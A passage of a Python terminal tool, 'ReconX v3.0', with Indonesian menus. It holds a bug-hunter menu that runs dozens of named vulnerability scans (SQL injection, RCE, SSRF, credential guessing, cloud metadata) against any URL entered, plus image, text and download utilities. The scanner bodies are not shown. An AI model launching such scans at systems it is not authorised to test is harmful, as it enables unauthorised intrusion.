    "100":("all",        "🚀 ALL SCAN (Semua Mode)",         "Jalankan semua 99 scan sekaligus"),
}

def bug_hunter_menu():
    while True:
        clear()
        print(MAIN_BANNER)
        print(f"  {C.RED}{C.BOLD}{'═'*55}{C.RESET}")
        print(f"  {C.RED}{C.BOLD}  🐛  BUG HUNTER — PILIH SCAN{C.RESET}")
        print(f"  {C.RED}{'═'*55}{C.RESET}\n")

        for key, (mode, title, desc) in BUG_MODES.items():
            num_col = C.YELLOW if key == "11" else C.GREEN
            title_col = C.ORANGE if key == "11" else C.WHITE
            print(f"  {num_col}[ {key:>2} ]{C.RESET}  {title_col}{C.BOLD}{title}{C.RESET}")
            print(f"  {C.DIM}         {desc}{C.RESET}\n")

        print(f"  {C.DIM}[  0 ]  ← Kembali ke Menu Utama{C.RESET}")
        print(f"\n  {C.RED}{'═'*55}{C.RESET}")

        pilihan = input(f"\n  {C.CYAN}➤ Pilih [{C.BOLD}1-100{C.RESET}{C.CYAN}] atau 0 untuk kembali: {C.RESET}").strip()

        if pilihan == "0":
            return
        elif pilihan in BUG_MODES:
            mode_key, title, _ = BUG_MODES[pilihan]

            # Minta URL target
            print(f"\n  {C.CYAN}{'─'*55}{C.RESET}")
            print(f"  {C.BOLD}  Mode: {title}{C.RESET}")
            print(f"  {C.CYAN}{'─'*55}{C.RESET}")
            print(f"  {C.DIM}  Contoh: http://example.com atau example.com{C.RESET}")
            target_url = input(f"\n  {C.YELLOW}➤ Masukkan URL target: {C.RESET}").strip()

            if not target_url:
                print(f"  {C.RED}[!] URL tidak boleh kosong!{C.RESET}")
                input(f"\n  {C.DIM}Tekan Enter untuk kembali...{C.RESET}")
                continue

            if not target_url.startswith("http"):
                target_url = "http://" + target_url

            # Pilihan thread & show (hanya untuk mode yang butuh threading)
            HTTP_QUEUE_MODES = {"dir","file","sub","api","backup","vuln","params"}
            needs_thread = mode_key in HTTP_QUEUE_MODES or mode_key == "all"

            threads_n = 20
            show_filter = "found"
            if needs_thread:
                print(f"\n  {C.DIM}  Thread (default 20, max 100):{C.RESET}")
                t_in = input(f"  {C.CYAN}➤ Threads [Enter=20]: {C.RESET}").strip()
                threads_n = int(t_in) if t_in.isdigit() else 20
                threads_n = max(1, min(threads_n, 100))
                print(f"\n  {C.DIM}  Filter output: found / ok / all{C.RESET}")
                s_in = input(f"  {C.CYAN}➤ Show [Enter=found]: {C.RESET}").strip().lower()
                show_filter = s_in if s_in in ("found","ok","all") else "found"

            # Konfirmasi
            print(f"\n  {C.CYAN}{'═'*55}{C.RESET}")
            print(f"  {C.BOLD}  Target : {C.CYAN}{target_url}{C.RESET}")
            print(f"  {C.BOLD}  Mode   : {C.YELLOW}{mode_key.upper()}{C.RESET}")
            if needs_thread:
                print(f"  {C.BOLD}  Threads: {C.GREEN}{threads_n}{C.RESET}")
            print(f"  {C.CYAN}{'═'*55}{C.RESET}")
            confirm = input(f"\n  {C.RED}➤ Mulai scan? [y/N]: {C.RESET}").strip().lower()

            if confirm != "y":
                print(f"  {C.DIM}Dibatalkan.{C.RESET}")
                input(f"\n  {C.DIM}Tekan Enter...{C.RESET}")
                continue

            # ── Dispatch map: mode_key → fungsi ──
            DIRECT_DISPATCH = {
                "headers":    lambda t: run_headers(t),
                "tech":       lambda t: run_tech(t),
                "ports":      lambda t: run_ports(t, threads_count=threads_n),
                "sqli":       lambda t: run_sqli(t),
                "xss":        lambda t: run_xss(t),
                "lfi":        lambda t: run_lfi(t),
                "ssrf":       lambda t: run_ssrf(t),
                "rce":        lambda t: run_rce(t),
                "openredir":  lambda t: run_openredir(t),
                "xxe":        lambda t: run_xxe(t),
                "idor":       lambda t: run_idor(t),
                "upload":     lambda t: run_upload(t),
                "login_bf":   lambda t: run_login_finder(t),
                "whois":      lambda t: run_whois(t),
                "dns":        lambda t: run_dns(t),
                "ip_info":    lambda t: run_ip_info(t),
                "robots":     lambda t: run_robots(t),
                "ssl":        lambda t: run_ssl(t),
                "http_meth":  lambda t: run_http_methods(t),
                "cors":       lambda t: run_cors(t),
                "cookie":     lambda t: run_cookie(t),
                "redirect":   lambda t: run_redirect_trace(t),
                "waf":        lambda t: run_waf(t),
                "vhost":      lambda t: run_vhost(t),
                "js_scan":    lambda t: run_js_scan(t),
                "email_leak": lambda t: run_email_leak(t),
                "comment":    lambda t: run_comment_scan(t),
                "form_scan":  lambda t: run_form_scan(t),
                "link_scan":  lambda t: run_link_scan(t),
                "img_scan":   lambda t: run_img_scan(t),
                "meta_scan":  lambda t: run_meta_scan(t),
                "wplugin":    lambda t: run_wp_plugins(t),
                "wtheme":     lambda t: run_wp_themes(t),
                "ssti":       lambda t: run_ssti(t),
                "crlf":       lambda t: run_crlf(t),
                "host_hdr":   lambda t: run_host_header(t),
                "http_smugg": lambda t: run_http_smuggling(t),
                "s3_enum":    lambda t: run_s3_enum(t),
                "jwt_scan":   lambda t: run_jwt_scan(t),
                "graphql_i":  lambda t: run_graphql(t),
                "spring":     lambda t: run_spring(t),
                "firebase":   lambda t: run_firebase(t),
                # ── Tools 50-99 ──
                "nuclei_sim": lambda t: run_nuclei_sim(t),
                "nosqli":     lambda t: run_nosqli(t),
                "ldapi":      lambda t: run_ldapi(t),
                "xpathi":     lambda t: run_xpathi(t),
                "htmli":      lambda t: run_htmli(t),
                "cmdi":       lambda t: run_cmdi(t),
                "tpli":       lambda t: run_tpli(t),
                "wayback":    lambda t: run_wayback(t),
                "cert_trans": lambda t: run_cert_trans(t),
                "favicon_hash":lambda t: run_favicon_hash(t),
                "asn_lookup": lambda t: run_asn_lookup(t),
                "shodan_grab":lambda t: run_shodan_grab(t),
                "tech_deep":  lambda t: run_tech_deep(t),
                "github_dork":lambda t: run_github_dork(t),
                "google_dork":lambda t: run_google_dork(t),
                "user_enum":  lambda t: run_user_enum(t),
                "path_enum":  lambda t: run_path_enum(t),
                "ext_fuzz":   lambda t: run_ext_fuzz(t),
                "api_ver":    lambda t: run_api_ver(t),
                "param_mine": lambda t: run_param_mine(t),
                "endpoint_fuzz":lambda t: run_endpoint_fuzz(t),
                "weak_pass":  lambda t: run_weak_pass(t),
                "default_cred":lambda t: run_default_cred(t),
                "token_leak": lambda t: run_token_leak(t),
                "session_fix":lambda t: run_session_fix(t),
                "oauth_test": lambda t: run_oauth_test(t),
                "file_ext":   lambda t: run_file_ext(t),
                "log_leak":   lambda t: run_log_leak(t),
                "config_leak":lambda t: run_config_leak(t),
                "source_leak":lambda t: run_source_leak(t),
                "secret_scan":lambda t: run_secret_scan(t),
                "cloud_meta": lambda t: run_cloud_meta(t),
                "docker_exp": lambda t: run_docker_exp(t),
                "k8s_exp":    lambda t: run_k8s_exp(t),
                "jenkins_exp":lambda t: run_jenkins_exp(t),
                "elastic_exp":lambda t: run_elastic_exp(t),
                "wp_vuln":    lambda t: run_wp_vuln(t),
                "drupal_scan":lambda t: run_drupal_scan(t),
                "joomla_scan":lambda t: run_joomla_scan(t),
                "laravel_scan":lambda t: run_laravel_scan(t),
                "django_scan":lambda t: run_django_scan(t),
                "tls_scan":   lambda t: run_tls_scan(t),
                "websocket":  lambda t: run_websocket(t),
                "rate_limit": lambda t: run_rate_limit(t),
                "http2_check":lambda t: run_http2_check(t),
                "cache_poison":lambda t: run_cache_poison(t),
                "subdomain_take":lambda t: run_subdomain_take(t),
                "prototype":  lambda t: run_prototype(t),
                "email_header":lambda t: run_email_header(t),
                "smuggle_adv":lambda t: run_smuggle_adv(t),
            }

            # Mode yang pakai HTTP queue worker
            HTTP_QUEUE_MODES_LIST = ["dir","file","sub","api","backup","vuln","params"]
            ALL_MODES_LIST = [
                "dir","file","sub","headers","tech","vuln","api","backup","params","ports",
                "sqli","xss","lfi","ssrf","rce","openredir","xxe","idor","upload","login_bf",
                "whois","dns","ip_info","robots","ssl","http_meth","cors","cookie","redirect",
                "waf","vhost","js_scan","email_leak","comment","form_scan","link_scan",
                "img_scan","meta_scan","wplugin","wtheme","ssti","crlf","host_hdr",
                "http_smugg","s3_enum","jwt_scan","graphql_i","spring","firebase",
                "nuclei_sim","nosqli","ldapi","xpathi","htmli","cmdi","tpli",
                "wayback","cert_trans","favicon_hash","asn_lookup","shodan_grab","tech_deep",
                "github_dork","google_dork","user_enum","path_enum","ext_fuzz","api_ver",
                "param_mine","endpoint_fuzz","weak_pass","default_cred","token_leak",
                "session_fix","oauth_test","file_ext","log_leak","config_leak","source_leak",
                "secret_scan","cloud_meta","docker_exp","k8s_exp","jenkins_exp","elastic_exp",
                "wp_vuln","drupal_scan","joomla_scan","laravel_scan","django_scan",
                "tls_scan","websocket","rate_limit","http2_check","cache_poison",
                "subdomain_take","prototype","email_header","smuggle_adv",
            ]

            modes_to_run = ALL_MODES_LIST if mode_key == "all" else [mode_key]

            print(f"\n  {C.DIM}{'─'*90}{C.RESET}")
            start = time.time()

            # Jalankan: HTTP queue dulu, sisanya direct dispatch
            http_q_modes = [m for m in modes_to_run if m in HTTP_QUEUE_MODES_LIST]
            direct_modes = [m for m in modes_to_run if m in DIRECT_DISPATCH]

            if http_q_modes:
                run_http_scan(target_url, http_q_modes, threads_n, show=show_filter)

            for m in direct_modes:
                DIRECT_DISPATCH[m](target_url)

            elapsed = time.time() - start
            print_summary_results(elapsed)

            # Simpan hasil?
            save_opt = input(f"  {C.CYAN}➤ Simpan hasil? Masukkan nama file (Enter=skip): {C.RESET}").strip()
            if save_opt:
                fname = save_opt if save_opt.endswith(".txt") else save_opt+".txt"
                with open(fname,"w") as f:
                    f.write(f"# ReconX v3.0 Results — {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                    f.write(f"# Target: {target_url}\n")
                    f.write(f"# Modes: {', '.join(modes_to_run)}\n")
                    f.write("# " + "─"*100 + "\n")
                    for r in sorted(results, key=lambda x:(x['label'],x['code'] or 999)):
                        f.write(f"  [{r['label']:<8}] {r['url']:<55} {str(r['code']):<6} {r['status']:<25} {r['size']}B\n")
                print(f"  {C.GREEN}[✓]{C.RESET} Hasil disimpan ke {C.CYAN}{fname}{C.RESET}")

            input(f"\n  {C.DIM}Tekan Enter untuk kembali ke menu Bug Hunter...{C.RESET}")
        else:
            print(f"  {C.RED}[!] Pilihan tidak valid!{C.RESET}")
            time.sleep(1)

# ╔═══════════════════════════════════════════════════════════════════╗
#  KATEGORI 2: STYLE
# ╚═══════════════════════════════════════════════════════════════════╝
STYLE_MODES = {
    "1": ("sketch",      "🖊  Gambar → Sketsa",          "Konversi gambar jadi sketsa pensil"),
    "2": ("grayscale",   "⬛ Gambar → Hitam Putih",      "Konversi gambar ke grayscale"),
    "3": ("invert",      "🔄 Gambar → Invert Warna",     "Balik warna gambar"),
    "4": ("blur",        "🌫  Gambar → Blur Effect",      "Tambahkan efek blur pada gambar"),
    "5": ("pixel",       "🔲 Gambar → Pixel Art",        "Konversi gambar ke style pixel art"),
    "6": ("ascii",       "🔤 Gambar → ASCII Art",        "Konversi gambar ke karakter ASCII"),
    "7": ("text_banner", "🔡 Teks → Banner ASCII",       "Buat teks jadi banner ASCII keren"),
    "8": ("text_book",   "📖 Teks → Tulisan Buku",       "Format teks seperti tulisan buku"),
    "9": ("text_upper",  "📢 Teks → UPPERCASE Bold",     "Ubah teks jadi uppercase"),
    "10":("text_morse",  "📡 Teks → Kode Morse",         "Konversi teks ke kode morse"),
    "11":("text_binary", "💻 Teks → Kode Biner",         "Konversi teks ke representasi biner"),
    "12":("text_reverse","↩️  Teks → Teks Terbalik",     "Balik urutan karakter teks"),
}

MORSE_CODE = {
    'A':'.-','B':'-...','C':'-.-.','D':'-..','E':'.','F':'..-.','G':'--.','H':'....',
    'I':'..','J':'.---','K':'-.-','L':'.-..','M':'--','N':'-.','O':'---','P':'.--.','Q':'--.-',
    'R':'.-.','S':'...','T':'-','U':'..-','V':'...-','W':'.--','X':'-..-','Y':'-.--','Z':'--..',
    '0':'-----','1':'.----','2':'..---','3':'...--','4':'....-','5':'.....','6':'-....','7':'--...',
    '8':'---..','9':'----.','.':'.-.-.-',',':'--..--','?':'..--..','!':'-.-.--',' ':' / '
}

def check_pillow():
    try:
        from PIL import Image, ImageFilter, ImageOps
        return True
    except ImportError:
        return False

def style_sketch(path):
    try:
        from PIL import Image, ImageFilter
        img = Image.open(path).convert("L")
        inv = img.point(lambda p: 255 - p)
        blurred = inv.filter(ImageFilter.GaussianBlur(radius=21))
        sketch = img.point(lambda p: p)

        def dodge(a, b):
            return min(int(a * 255 / (256 - b)), 255) if b != 255 else 255

        sketch = Image.new("L", img.size)
        for x in range(img.size[0]):
            for y in range(img.size[1]):
                a = img.getpixel((x, y))
                b = blurred.getpixel((x, y))
                sketch.putpixel((x, y), dodge(a, b))

        out = path.rsplit(".",1)[0] + "_sketch.png"
        sketch.save(out)
        return out
    except Exception as e:
        return None, str(e)

def style_image_simple(path, mode):
    try:
        from PIL import Image, ImageFilter, ImageOps
        img = Image.open(path)
        out = path.rsplit(".",1)[0]

        if mode == "grayscale":
            result = img.convert("L"); out += "_grayscale.png"
        elif mode == "invert":
            result = ImageOps.invert(img.convert("RGB")); out += "_invert.png"
        elif mode == "blur":
            result = img.filter(ImageFilter.GaussianBlur(radius=5)); out += "_blur.png"
        elif mode == "pixel":
            small = img.resize((img.width//8, img.height//8), Image.NEAREST)
            result = small.resize((img.width, img.height), Image.NEAREST); out += "_pixel.png"
        else:
            return None

        result.save(out)
        return out
    except Exception as e:
        return None

def style_ascii_art(path, width=80):
    try:
        from PIL import Image
        chars = "@#S%?*+;:,. "
        img = Image.open(path).convert("L")
        ratio = img.height / img.width * 0.55
        new_h = int(width * ratio)
        img = img.resize((width, new_h))
        lines = []
        for y in range(new_h):
            row = ""
            for x in range(width):
                pixel = img.getpixel((x, y))
                row += chars[int(pixel / 255 * (len(chars)-1))]
            lines.append(row)
        return "\n".join(lines)
    except Exception as e:
        return None

ASCII_LETTERS = {
    'A':['  █  ','█   █','█████','█   █','█   █'],
    'B':['████ ','█   █','████ ','█   █','████ '],
    'C':[' ████','█    ','█    ','█    ',' ████'],
    'D':['████ ','█   █','█   █','█   █','████ '],
    'E':['█████','█    ','████ ','█    ','█████'],
    'F':['█████','█    ','████ ','█    ','█    '],
    'G':[' ████','█    ','█  ██','█   █',' ████'],
    'H':['█   █','█   █','█████','█   █','█   █'],
    'I':['█████','  █  ','  █  ','  █  ','█████'],
    'J':['█████','   █ ','   █ ','█  █ ',' ██  '],
    'K':['█   █','█  █ ','███  ','█  █ ','█   █'],
    'L':['█    ','█    ','█    ','█    ','█████'],
    'M':['█   █','██ ██','█ █ █','█   █','█   █'],
    'N':['█   █','██  █','█ █ █','█  ██','█   █'],
    'O':[' ███ ','█   █','█   █','█   █',' ███ '],
    'P':['████ ','█   █','████ ','█    ','█    '],
    'Q':[' ███ ','█   █','█ █ █','█  ██',' ████'],
    'R':['████ ','█   █','████ ','█  █ ','█   █'],
    'S':[' ████','█    ',' ███ ','    █','████ '],
    'T':['█████','  █  ','  █  ','  █  ','  █  '],
    'U':['█   █','█   █','█   █','█   █',' ███ '],
    'V':['█   █','█   █','█   █',' █ █ ','  █  '],
    'W':['█   █','█   █','█ █ █','██ ██','█   █'],
    'X':['█   █',' █ █ ','  █  ',' █ █ ','█   █'],
    'Y':['█   █',' █ █ ','  █  ','  █  ','  █  '],
    'Z':['█████','   █ ','  █  ',' █   ','█████'],
    ' ':['     ','     ','     ','     ','     '],
    '0':[' ███ ','█  ██','█ █ █','██  █',' ███ '],
    '1':['  █  ',' ██  ','  █  ','  █  ','█████'],
    '2':[' ███ ','█   █','  ██ ',' █   ','█████'],
    '3':['████ ','    █','  ██ ','    █','████ '],
    '!':['  █  ','  █  ','  █  ','     ','  █  '],
    '?':[' ███ ','    █','  ██ ','     ','  █  '],
}

def text_to_ascii_banner(text, color=C.CYAN):
    text = text.upper()
    valid = [c for c in text if c in ASCII_LETTERS]
    if not valid: return None
    rows = ["","","","",""]
    for char in valid:
        letter = ASCII_LETTERS.get(char, ASCII_LETTERS[' '])
        for i in range(5):
            rows[i] += letter[i] + "  "
    return color + C.BOLD + "\n".join(f"  {r}" for r in rows) + C.RESET

def text_book_format(text, width=60):
    words = text.split()
    lines = []
    current = ""
    for word in words:
        if len(current) + len(word) + 1 <= width:
            current = (current + " " + word).strip()
        else:
            if current: lines.append(current)
            current = word
    if current: lines.append(current)

    out = []
    out.append(f"  {C.DIM}{'─'*width}{C.RESET}")
    out.append(f"  {C.ITALIC if hasattr(C,'ITALIC') else ''}{C.WHITE}")
    indent = True
    for i, line in enumerate(lines):
        prefix = "    " if indent else "  "
        indent = False
        if not line.strip(): indent = True
        out.append(f"{prefix}{line}")
    out.append(f"{C.RESET}")
    out.append(f"  {C.DIM}{'─'*width}{C.RESET}")
    return "\n".join(out)

def text_to_morse(text):
    result = []
    for c in text.upper():
        if c in MORSE_CODE:
            result.append(MORSE_CODE[c])
    return " ".join(result)

def text_to_binary(text):
    return " ".join(format(ord(c), '08b') for c in text)

def style_menu():
    while True:
        clear()
        print(MAIN_BANNER)
        print(f"  {C.PURPLE}{C.BOLD}{'═'*55}{C.RESET}")
        print(f"  {C.PURPLE}{C.BOLD}  🎨  STYLE TOOLS{C.RESET}")
        print(f"  {C.PURPLE}{'═'*55}{C.RESET}\n")

        print(f"  {C.CYAN}{C.BOLD}  ── 🖼  IMAGE TOOLS ──{C.RESET}\n")
        for k in ["1","2","3","4","5","6"]:
            _, title, desc = STYLE_MODES[k]
            print(f"  {C.GREEN}[ {k:>2} ]{C.RESET}  {C.BOLD}{title}{C.RESET}")
            print(f"  {C.DIM}         {desc}{C.RESET}\n")

        print(f"  {C.CYAN}{C.BOLD}  ── 🔤  TEXT TOOLS ──{C.RESET}\n")
        for k in ["7","8","9","10","11","12"]:
            _, title, desc = STYLE_MODES[k]
            print(f"  {C.GREEN}[ {k:>2} ]{C.RESET}  {C.BOLD}{title}{C.RESET}")
            print(f"  {C.DIM}         {desc}{C.RESET}\n")

        print(f"  {C.DIM}[  0 ]  ← Kembali{C.RESET}")
        print(f"\n  {C.PURPLE}{'═'*55}{C.RESET}")

        pilihan = input(f"\n  {C.CYAN}➤ Pilih [1-12] atau 0: {C.RESET}").strip()

        if pilihan == "0":
            return

        elif pilihan in ("1","2","3","4","5","6"):
            # Image tools
            mode_key = STYLE_MODES[pilihan][0]
            mode_title = STYLE_MODES[pilihan][1]

            print(f"\n  {C.CYAN}{'─'*55}{C.RESET}")
            print(f"  {C.BOLD}  Mode: {mode_title}{C.RESET}")

            if not check_pillow():
                print(f"\n  {C.RED}[!] Pillow belum terinstall!{C.RESET}")
                print(f"  {C.YELLOW}    Install dengan: pip install Pillow{C.RESET}")
                input(f"\n  {C.DIM}Tekan Enter untuk kembali...{C.RESET}")
                continue

            img_path = input(f"\n  {C.YELLOW}➤ Masukkan path gambar: {C.RESET}").strip().strip('"').strip("'")
            if not os.path.isfile(img_path):
                print(f"  {C.RED}[!] File tidak ditemukan: {img_path}{C.RESET}")
                input(f"\n  {C.DIM}Tekan Enter...{C.RESET}")
                continue

            print(f"\n  {C.CYAN}⏳ Memproses...{C.RESET}")

            if mode_key == "sketch":
                out = style_sketch(img_path)
            elif mode_key == "ascii":
                result = style_ascii_art(img_path)
                if result:
                    print(f"\n{result}")
                    save = input(f"\n  {C.CYAN}➤ Simpan ASCII ke file? [Enter=skip / nama file]: {C.RESET}").strip()
                    if save:
                        with open(save,"w") as f: f.write(result)
                        print(f"  {C.GREEN}[✓] Disimpan ke {save}{C.RESET}")
                else:
                    print(f"  {C.RED}[!] Gagal konversi ASCII{C.RESET}")
                input(f"\n  {C.DIM}Tekan Enter...{C.RESET}")
                continue
            else:
                out = style_image_simple(img_path, mode_key)

            if out and os.path.isfile(out):
                print(f"\n  {C.GREEN}[✓] Berhasil! Disimpan ke:{C.RESET}")
                print(f"  {C.CYAN}    {out}{C.RESET}")
            else:
                print(f"  {C.RED}[!] Gagal memproses gambar{C.RESET}")
            input(f"\n  {C.DIM}Tekan Enter...{C.RESET}")

        elif pilihan in ("7","8","9","10","11","12"):
            # Text tools
            mode_key = STYLE_MODES[pilihan][0]
            mode_title = STYLE_MODES[pilihan][1]
            print(f"\n  {C.CYAN}{'─'*55}{C.RESET}")
            print(f"  {C.BOLD}  Mode: {mode_title}{C.RESET}")
            teks = input(f"\n  {C.YELLOW}➤ Masukkan teks: {C.RESET}").strip()
            if not teks:
                print(f"  {C.RED}[!] Teks kosong!{C.RESET}")
                input(f"\n  {C.DIM}Tekan Enter...{C.RESET}")
                continue

            print(f"\n  {C.CYAN}{'─'*55}{C.RESET}")
            print(f"  {C.BOLD}  Hasil:{C.RESET}\n")

            if mode_key == "text_banner":
                result = text_to_ascii_banner(teks)
                print(result if result else f"  {C.DIM}Karakter tidak didukung{C.RESET}")
            elif mode_key == "text_book":
                print(text_book_format(teks))
            elif mode_key == "text_upper":
                print(f"  {C.BOLD}{C.WHITE}{teks.upper()}{C.RESET}")
            elif mode_key == "text_morse":
                morse = text_to_morse(teks)
                print(f"  {C.YELLOW}{morse}{C.RESET}")
            elif mode_key == "text_binary":
                binary = text_to_binary(teks)
                print(f"  {C.GREEN}{binary}{C.RESET}")
            elif mode_key == "text_reverse":
                print(f"  {C.CYAN}{teks[::-1]}{C.RESET}")

            print(f"\n  {C.CYAN}{'─'*55}{C.RESET}")
            input(f"\n  {C.DIM}Tekan Enter...{C.RESET}")
        else:
            print(f"  {C.RED}[!] Pilihan tidak valid!{C.RESET}")
            time.sleep(1)

# ╔═══════════════════════════════════════════════════════════════════╗
#  KATEGORI 3: DOWNLOAD
# ╚═══════════════════════════════════════════════════════════════════╝
DOWNLOAD_MODES = {
    "1": ("file",    "📄 Download File",         "Download file dari URL (semua jenis)"),
    "2": ("image",   "🖼  Download Gambar",        "Download gambar dari URL"),
    "3": ("doc",     "📋 Download Dokumen",       "Download PDF, DOCX, XLSX, dll"),
    "4": ("video",   "🎬 Download Video",         "Download video (MP4, dll) dari URL"),
    "5": ("audio",   "🎵 Download Audio",         "Download file audio (MP3, WAV, dll)"),
    "6": ("batch",   "📦 Batch Download",         "Download banyak URL sekaligus dari file list"),
    "7": ("info",    "🔍 Cek Info URL",           "Cek ukuran & tipe file sebelum download"),
}

def check_url_info(url):
    try:
        r = requests.head(url, timeout=10, verify=False, allow_redirects=True)
        content_type = r.headers.get("Content-Type","unknown")
        content_len  = r.headers.get("Content-Length","unknown")
        size_str = f"{int(content_len)//1024} KB" if content_len.isdigit() else "unknown"
        return r.status_code, content_type, size_str, r.url
    except Exception as e:
        return None, str(e), "?", url

def download_file(url, save_dir=".", filename=None):
    try:
        if not os.path.isdir(save_dir):
            os.makedirs(save_dir, exist_ok=True)

        # Dapatkan nama file dari URL jika tidak disediakan
        if not filename:
            parsed = urlparse(url)
            filename = os.path.basename(parsed.path)
            if not filename:
                filename = "downloaded_file_" + datetime.now().strftime("%H%M%S")

        filepath = os.path.join(save_dir, filename)

        print(f"\n  {C.CYAN}⬇  Mengunduh: {url[:60]}...{C.RESET}")
        print(f"  {C.DIM}  Simpan ke : {filepath}{C.RESET}\n")

        r = requests.get(url, stream=True, timeout=30, verify=False,
                         headers={"User-Agent":"Mozilla/5.0 (ReconX/3.0)"})

        if r.status_code != 200:
            return False, f"HTTP {r.status_code}"

        total_size = int(r.headers.get("Content-Length", 0))
        downloaded = 0
        block_size = 8192

        with open(filepath, "wb") as f:
            for chunk in r.iter_content(block_size):
                if chunk:
                    f.write(chunk)
                    downloaded += len(chunk)
                    if total_size > 0:
                        pct = int((downloaded / total_size) * 40)
                        bar = f"{'█'*pct}{'░'*(40-pct)}"
                        size_dl = f"{downloaded//1024} KB" if downloaded < 1024*1024 else f"{downloaded//1024//1024} MB"
                        sys.stdout.write(f"\r  {C.CYAN}[{bar}]{C.RESET} {size_dl}")
                        sys.stdout.flush()

        sys.stdout.write("\r\033[K")
        size_final = os.path.getsize(filepath)
        size_str = f"{size_final//1024} KB" if size_final < 1024*1024 else f"{size_final//1024//1024:.1f} MB"
        print(f"  {C.GREEN}[✓]{C.RESET} Download selesai! {C.CYAN}{filename}{C.RESET} ({C.YELLOW}{size_str}{C.RESET})")
        return True, filepath

    except Exception as e:
        return False, str(e)

def download_menu():
    while True:
        clear()
        print(MAIN_BANNER)
        print(f"  {C.YELLOW}{C.BOLD}{'═'*55}{C.RESET}")
        print(f"  {C.YELLOW}{C.BOLD}  📥  DOWNLOAD TOOLS{C.RESET}")
        print(f"  {C.YELLOW}{'═'*55}{C.RESET}\n")

        for k, (mode, title, desc) in DOWNLOAD_MODES.items():
            print(f"  {C.GREEN}[ {k} ]{C.RESET}  {C.BOLD}{title}{C.RESET}")
            print(f"  {C.DIM}         {desc}{C.RESET}\n")

        print(f"  {C.DIM}[ 0 ]  ← Kembali{C.RESET}")
        print(f"\n  {C.YELLOW}{'═'*55}{C.RESET}")

        pilihan = input(f"\n  {C.CYAN}➤ Pilih [1-7] atau 0: {C.RESET}").strip()

        if pilihan == "0":
            return

        elif pilihan == "7":
            # Cek info URL
            print(f"\n  {C.CYAN}{'─'*55}{C.RESET}")
            print(f"  {C.BOLD}  🔍 Cek Info URL{C.RESET}")
            url = input(f"\n  {C.YELLOW}➤ Masukkan URL: {C.RESET}").strip()
            if not url:
                input(f"\n  {C.DIM}Tekan Enter...{C.RESET}"); continue

            print(f"\n  {C.CYAN}⏳ Mengecek...{C.RESET}")
            code, ctype, size, final = check_url_info(url)
            print(f"\n  {C.CYAN}{'─'*50}{C.RESET}")
            if code:
                print(f"  {C.BOLD}  Status       : {C.GREEN}{code}{C.RESET}")
                print(f"  {C.BOLD}  Content-Type : {C.YELLOW}{ctype}{C.RESET}")
                print(f"  {C.BOLD}  Ukuran       : {C.CYAN}{size}{C.RESET}")
                print(f"  {C.BOLD}  Final URL    : {C.DIM}{final}{C.RESET}")
            else:
                print(f"  {C.RED}[✗] Error: {ctype}{C.RESET}")
            input(f"\n  {C.DIM}Tekan Enter...{C.RESET}")

        elif pilihan == "6":
            # Batch download
            print(f"\n  {C.CYAN}{'─'*55}{C.RESET}")
            print(f"  {C.BOLD}  📦 Batch Download{C.RESET}")
            print(f"  {C.DIM}  Buat file .txt berisi daftar URL (1 per baris){C.RESET}")
            list_file = input(f"\n  {C.YELLOW}➤ Path file list URL: {C.RESET}").strip().strip('"')
            if not os.path.isfile(list_file):
                print(f"  {C.RED}[!] File tidak ditemukan!{C.RESET}")
                input(f"\n  {C.DIM}Tekan Enter...{C.RESET}"); continue

            save_dir = input(f"  {C.YELLOW}➤ Folder simpan [Enter=./downloads]: {C.RESET}").strip() or "./downloads"

            with open(list_file) as f:
                urls = [l.strip() for l in f if l.strip() and not l.startswith("#")]

            print(f"\n  {C.CYAN}  Total URL: {len(urls)}{C.RESET}\n")
            sukses, gagal = 0, 0
            for i, url in enumerate(urls, 1):
                print(f"  {C.DIM}[{i}/{len(urls)}]{C.RESET} {url[:60]}")
                ok, result = download_file(url, save_dir)
                if ok: sukses += 1
                else:
                    gagal += 1
                    print(f"  {C.RED}[✗] Gagal: {result}{C.RESET}")

            print(f"\n  {C.GREEN}[✓] Selesai! Sukses: {sukses} | Gagal: {gagal}{C.RESET}")
            input(f"\n  {C.DIM}Tekan Enter...{C.RESET}")

        elif pilihan in ("1","2","3","4","5"):
            mode_key, mode_title, _ = DOWNLOAD_MODES[pilihan]

            type_hint = {
                "1": "semua file",
                "2": "gambar (jpg, png, gif, webp, dll)",
                "3": "dokumen (pdf, docx, xlsx, dll)",
                "4": "video (mp4, mkv, avi, dll)",
                "5": "audio (mp3, wav, flac, dll)"
            }.get(pilihan, "file")

            print(f"\n  {C.CYAN}{'─'*55}{C.RESET}")
            print(f"  {C.BOLD}  {mode_title}{C.RESET}")
            print(f"  {C.DIM}  Tipe: {type_hint}{C.RESET}")
            url = input(f"\n  {C.YELLOW}➤ Masukkan URL: {C.RESET}").strip()
            if not url:
                input(f"\n  {C.DIM}Tekan Enter...{C.RESET}"); continue

            if not url.startswith("http"):
                url = "http://" + url

            save_dir = input(f"  {C.YELLOW}➤ Folder simpan [Enter=./downloads]: {C.RESET}").strip() or "./downloads"
            fname = input(f"  {C.YELLOW}➤ Nama file simpan [Enter=auto]: {C.RESET}").strip() or None

            # Cek info dulu
            print(f"\n  {C.CYAN}⏳ Memeriksa URL...{C.RESET}")
            code, ctype, size, final = check_url_info(url)
            if code:
                print(f"  {C.DIM}  Tipe  : {ctype} | Ukuran: {size}{C.RESET}")
                confirm = input(f"\n  {C.GREEN}➤ Mulai download? [y/N]: {C.RESET}").strip().lower()
                if confirm != "y":
                    input(f"\n  {C.DIM}Tekan Enter...{C.RESET}"); continue

                ok, result = download_file(url, save_dir, fname)
                if not ok:
                    print(f"\n  {C.RED}[✗] Download gagal: {result}{C.RESET}")
            else:
                print(f"  {C.RED}[✗] Tidak bisa akses URL: {ctype}{C.RESET}")

            input(f"\n  {C.DIM}Tekan Enter...{C.RESET}")
        else:
            print(f"  {C.RED}[!] Pilihan tidak valid!{C.RESET}")
            time.sleep(1)

# ╔═══════════════════════════════════════════════════════════════════╗
#  MAIN LOOP
# ╚═══════════════════════════════════════════════════════════════════╝
# ╔═══════════════════════════════════════════════════════════════════╗
#  KATEGORI 4: NETWORK
# ╚═══════════════════════════════════════════════════════════════════╝

# ── Ping ──
def net_ping(host, count=5):
    print(f"\n  {C.CYAN}{C.BOLD}[PING] → {host}{C.RESET}")
    print(f"  {C.DIM}{'─'*55}{C.RESET}")
    param = "-n" if os.name == "nt" else "-c"
    cmd = ["ping", param, str(count), host]
    try:
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        for line in proc.stdout:
            line = line.rstrip()
            if not line: continue
